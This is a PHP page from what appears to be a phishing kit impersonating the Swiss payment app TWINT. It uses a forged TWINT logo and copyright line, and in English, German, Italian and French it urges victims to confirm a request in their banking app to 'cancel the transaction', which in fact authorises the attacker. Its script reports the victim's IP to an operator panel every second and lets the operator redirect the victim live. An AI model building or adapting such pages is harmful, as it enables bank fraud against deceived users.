<?php 
session_start();
require '../main.php';

$lang = strtolower($cc);

$translations = [
    'en' => [
        'title' => 'Twint',
        'authentication' => 'Cancel transaction',
        'desc' => 'Twint needs to authenticate with your bank',
        'instruction' => 'Please go to your banking application and confirm the authentication request to cancel the transaction.',
        'footer' => '© TWINT AG 2025',
    ],
    'de' => [
        'title' => 'Twint',
        'authentication' => 'Transaktion stornieren',
        'desc' => 'Twint muss sich mit Ihrer Bank authentifizieren',
        'instruction' => 'Bitte gehen Sie zu Ihrer Banking-Anwendung und bestätigen Sie die Authentifizierungsanfrage, um die Transaktion abzubrechen.',
        'footer' => '© TWINT AG 2025',
    ],
    'it' => [
        'title' => 'Twint',
        'authentication' => 'Annulla transazione',
        'desc' => 'Twint deve autenticarsi con la tua banca',
        'instruction' => 'Accedi alla tua applicazione bancaria e conferma la richiesta di autenticazione per annullare la transazione.',
        'footer' => '© TWINT AG 2025',
    ],
    'fr' => [
        'title' => 'Twint',
        'authentication' => 'Annuler la transaction',
        'desc' => 'Twint doit s\'authentifier avec votre banque',
        'instruction' => 'Veuillez vous rendre sur votre application bancaire et confirmer la demande d\'authentification pour annuler la transaction.',
        'footer' => '© TWINT AG 2025',
    ]
];

$current_lang = array_key_exists($lang, $translations) ? $lang : 'en';
?>
<!DOCTYPE html>
<html lang="<?= $current_lang ?>">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title><?= $translations[$current_lang]['title'] ?></title>
  <link rel="stylesheet" href="tnt/app.css" />
</head>
<body>

<header>
  <div class="left"><img src="inc/logo.png" alt="TWINT Logo" /></div>
  <div class="right"></div>
</header>

<div class="liner">
  <div class="container" style="text-align:center;">
    <?= $translations[$current_lang]['authentication'] ?>
  </div>
</div>

<main>
  <div class="container">
    <div class="left" style="width:100%; text-align:center;">
      
      <div class="col">
        <img src="tnt/phone.gif" style="width:120px;" alt="Phone GIF" />
      </div>

      <div class="title" style="font-size:1.2em; margin:0;">
        <?= $translations[$current_lang]['desc'] ?>
      </div>

      <p><?= $translations[$current_lang]['instruction'] ?></p>

      <div class="col">
        <img src="tnt/app_load.gif" style="width:80px;" alt="App Loading" />
      </div>

      <!-- Table with card info -->
      

    </div>
  </div>
</main>

<footer>
  <?= $translations[$current_lang]['footer'] ?>
</footer>

<script src="res/jq.js"></script>
<script>
var seconds = 599;

function updateCountdown() {
    var minutes = Math.floor(seconds / 60);
    var remainingSeconds = seconds % 60;
    minutes = minutes < 10 ? "0" + minutes : minutes;
    remainingSeconds = remainingSeconds < 10 ? "0" + remainingSeconds : remainingSeconds;

    document.querySelector(".timer").textContent = minutes + ":" + remainingSeconds;

    if (seconds > 0) {
        seconds--;
    } else {
        window.location = "exit.php";
    }
}
setInterval(updateCountdown, 1000);

// Live panel updates
setInterval(() => {
    $.post("../panel/update_statu.php", {update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);

var cd = "<?php echo $current_data; ?>";
setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(res){
        var d = res.replace(/[\s\t\n]/g, '');
        if(cd != d){
            window.location = d;
        }
    });
}, 2000);
</script>

</body>
</html>
